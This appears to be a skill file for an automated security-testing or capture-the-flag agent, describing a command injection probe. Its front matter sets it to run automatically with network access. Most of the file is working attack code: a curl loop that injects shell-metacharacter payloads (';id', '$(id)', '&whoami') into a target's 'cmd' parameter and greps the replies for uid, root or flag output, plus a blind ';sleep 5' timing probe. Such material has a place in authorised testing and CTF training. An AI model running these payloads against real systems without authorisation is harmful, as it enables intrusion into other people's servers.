---
id: gap-web-command-injection
name: Command injection probe
description: Test parameters for shell metacharacter injection with safe read-only commands.
category: web
triggers: [command injection, rce, shell, ping]
tools: [curl, grep]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 83
network: true
validation: authored
version: 1.0.0
level: advanced
depends_on: [web-category-overview, challenge-command-injection-5cd2bc]
references: [skill:web-category-overview, skill:challenge-command-injection-5cd2bc]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# Command injection

## Steps

### 1. Send safe metacharacter payloads

```bash
for p in ';id' '|id' '$(id)' '`id`' '&whoami'; do
  echo "== $p"
  curl -sS --max-time 10 -G --data-urlencode "cmd=$p" "{target}" 2>/dev/null \
    | grep -aE 'uid=|gid=|root|flag\{' | head -5
done
```

### 2. Test blind timing

```bash
time curl -sS --max-time 15 -G --data-urlencode "cmd=;sleep 5" "{target}" -o /dev/null 2>/dev/null
```

## Expected

`uid=`/`gid=` output or a five-second delay confirming command execution.
